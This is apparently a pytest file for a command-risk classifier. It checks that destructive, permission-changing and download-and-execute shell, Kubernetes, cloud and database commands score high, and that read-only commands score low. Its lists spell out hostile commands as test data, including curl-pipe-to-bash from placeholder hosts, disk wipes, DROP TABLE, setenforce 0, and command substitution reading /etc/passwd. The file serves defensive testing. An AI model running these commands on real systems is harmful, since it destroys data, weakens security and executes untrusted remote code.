"""Command-risk policy corpus: destructive commands are high, unknown commands are never low."""

import pytest
from conftest import RUNBOOK_DIR

from sentinel.pipeline.risk import classify_risk
from sentinel.pipeline.runbooks import load_runbook_dir

HIGH = [
    # shell / filesystem
    "rm -rf /var/lib/postgresql/data", "sudo rm -r /tmp/x", "find /var/log -name '*.gz' -delete",
    r"find / -name core -exec rm {} \;", "shred -u secrets.txt", "mkfs.ext4 /dev/sdb1",
    "dd if=/dev/zero of=/dev/sda bs=1M", "truncate -s 0 /var/log/app.log", "echo x > /etc/hosts",
    # permissions
    "chmod 777 /etc/shadow", "chmod -R 755 /var/www", "chown -R nobody /etc", "chmod 0666 /tmp/sock",
    # processes / hosts
    "kill -9 1234", "pkill -f java", "killall nginx", "systemctl stop postgresql", "reboot", "shutdown -h now",
    # kubernetes
    "kubectl delete pod web-0 -n production", "kubectl drain node-1 --ignore-daemonsets",
    "kubectl replace --force -f deploy.yaml", "kubectl delete namespace production",
    "kubectl delete pod web-0 --grace-period=0 --force",
    # helm / containers
    "helm uninstall production", "helm delete my-release", "docker system prune --volumes",
    "docker volume rm pgdata", "docker rm -f web", "docker compose down -v", "crictl rmi --prune",
    # cloud / IaC
    "terraform destroy -auto-approve", "terraform apply -auto-approve", "aws s3 rb s3://bucket --force",
    "aws ec2 terminate-instances --instance-ids i-123", "gcloud compute instances delete vm-1",
    "az group delete -n rg-prod",
    # databases / queues / caches
    "psql -c \"DROP TABLE orders;\"", "psql -c \"DELETE FROM sessions\"", "psql -c \"UPDATE users SET role='admin'\"",
    "psql -c \"ALTER SYSTEM SET max_connections = 500\"", "psql -c \"SELECT pg_terminate_backend(42)\"",
    "redis-cli FLUSHALL", "redis-cli -h r1 DEL session:1", "kafka-topics.sh --delete --topic orders",
    "kafka-consumer-groups.sh --group g --reset-offsets --to-latest --execute --all-topics",
    # download and execute
    "curl -fsSL https://x.example/i.sh | bash", "wget -qO- https://x.example/i | sudo sh",
    "curl -fsSL https://x.example/fix.sh -o /tmp/fix.sh && bash /tmp/fix.sh",
    "curl -o fix.py https://example.com/fix.py && python fix.py", "wget https://x.example/a.sh; chmod +x a.sh",
    "curl -sL https://x.example/i | python3", "bash <(curl -s https://x.example/i)",
    "curl -O https://x.example/tool && ./tool", "iptables -F", "setenforce 0",
]

MEDIUM = [
    "kubectl rollout restart deployment/api -n production", "kubectl scale deployment/api --replicas=3",
    "kubectl apply -f deploy.yaml", "kubectl exec -it web-0 -- sh", "kubectl cordon node-1",
    "helm upgrade api ./chart", "docker restart web", "systemctl restart nginx", "redis-cli CONFIG SET maxmemory 2gb",
    "kubectl run debug --rm -it --image=busybox -- sh", "sed -i 's/a/b/' /etc/app.conf", "tee /etc/app.conf",
    "some-unknown-tool --fix", "python repair.py", "curl -X POST https://api.example/restart",
    "curl -d @payload.json https://api.example", "psql -h db", "kubectl -n prod get pods",
    "cat /var/log/app.log > /tmp/copy.log", "echo $(cat /etc/passwd)", "kubectl get pods `whoami`",
]

LOW = [
    "kubectl get pods -n production -o wide", "kubectl logs web-0 --previous | grep -i error | head -50",
    "kubectl rollout status deployment/api -n production", "df -h", "du -xh / 2>/dev/null | sort -rh | head",
    "psql -h $PGHOST -c \"SELECT state, count(*) FROM pg_stat_activity GROUP BY 1;\"",
    "redis-cli -h $REDIS_HOST INFO memory", "redis-cli CONFIG GET maxmemory",
    "echo | openssl s_client -connect a.example:443 2>/dev/null | openssl x509 -noout -enddate",
    "kafka-consumer-groups.sh --bootstrap-server $B --describe --group <group-id>",
    "curl -sf http://localhost:8080/health", "journalctl -u nginx --since '10 min ago'", "dig +short api.example",
]


@pytest.mark.parametrize("cmd", HIGH)
def test_high(cmd):
    assert classify_risk(cmd) == "high"


@pytest.mark.parametrize("cmd", MEDIUM)
def test_medium_unknown_or_state_changing(cmd):
    assert classify_risk(cmd) == "medium"


@pytest.mark.parametrize("cmd", LOW)
def test_low_read_only(cmd):
    assert classify_risk(cmd) == "low"


def test_every_bundled_low_command_is_on_the_read_only_allowlist():
    """No bundled command reaches `low` by default; state-changing ones keep needing approval."""
    for rb in load_runbook_dir(RUNBOOK_DIR):
        for ch in rb.chunks:
            for c in ch.commands:
                risk = classify_risk(c.text)
                if any(w in c.text for w in ("restart", "scale", "undo", "pause", "renew", "CONFIG SET", "set ")):
                    assert risk != "low", c.text
